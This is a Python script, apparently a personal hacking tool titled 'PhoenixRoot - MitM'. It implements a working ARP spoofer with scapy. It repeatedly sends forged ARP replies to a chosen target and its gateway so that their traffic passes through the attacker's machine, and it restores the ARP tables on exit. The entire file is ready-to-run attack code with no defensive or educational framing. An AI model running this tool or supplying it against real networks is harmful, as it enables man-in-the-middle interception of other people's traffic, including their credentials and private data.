import sys
import argparse
import time
from scapy.all import *
from rich.console import Console
from rich.panel import Panel
from rich.text import Text

console = Console()

def banner():
    banner_text = Text("Welcome Mr. fury577", style="bold cyan")
    console.print(Panel(banner_text, title="[bold red]PhoenixRoot - MitM[/bold red]", subtitle="ARP Spoofer Tool", border_style="red"))

def get_mac(ip):
    # srp: send and receive packets at layer 2
    # timeout: wait for response, verbose=False: don't show info
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast/arp_request
    answered_list = srp(arp_request_broadcast, timeout=1, verbose=False)[0]
    return answered_list[0][1].hwsrc

def spoof(target_ip, spoof_ip):
    # hwdst: target hardware address, pdst: target IP address
    # psrc: source IP address (spoofed)
    target_mac = get_mac(target_ip)
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    send(packet, verbose=False)

def restore(destination_ip, source_ip):
    destination_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)
    # op=2: ARP reply
    packet = ARP(op=2, pdst=destination_ip, hwdst=destination_mac, psrc=source_ip, hwsrc=source_mac)
    send(packet, count=4, verbose=False)

def main():
    banner()
    parser = argparse.ArgumentParser(description="ARP Spoofer for MitM")
    parser.add_argument("-t", "--target", help="Target IP address")
    parser.add_argument("-g", "--gateway", help="Gateway IP address")
    
    args = parser.parse_args()
    
    if not args.target or not args.gateway:
        parser.print_help()
        return

    target_ip = args.target
    gateway_ip = args.gateway

    try:
        sent_packets_count = 0
        console.print(f"[bold yellow][!] Starting ARP spoofing... Target: {target_ip}, Gateway: {gateway_ip}[/bold yellow]")
        while True:
            spoof(target_ip, gateway_ip)
            spoof(gateway_ip, target_ip)
            sent_packets_count += 2
            console.print(f"\r[bold green][+] Packets sent: {sent_packets_count}[/bold green]", end="")
            time.sleep(2)
    except KeyboardInterrupt:
        console.print("\n[bold red][!] Detected CTRL+C ... Resetting ARP tables... Please wait.[/bold red]")
        restore(target_ip, gateway_ip)
        restore(gateway_ip, target_ip)
        console.print("[bold green][+] ARP tables restored. Quitting.[/bold green]")
    except Exception as e:
        console.print(f"\n[bold red][!] Error: {e}[/bold red]")

if __name__ == "__main__":
    main()
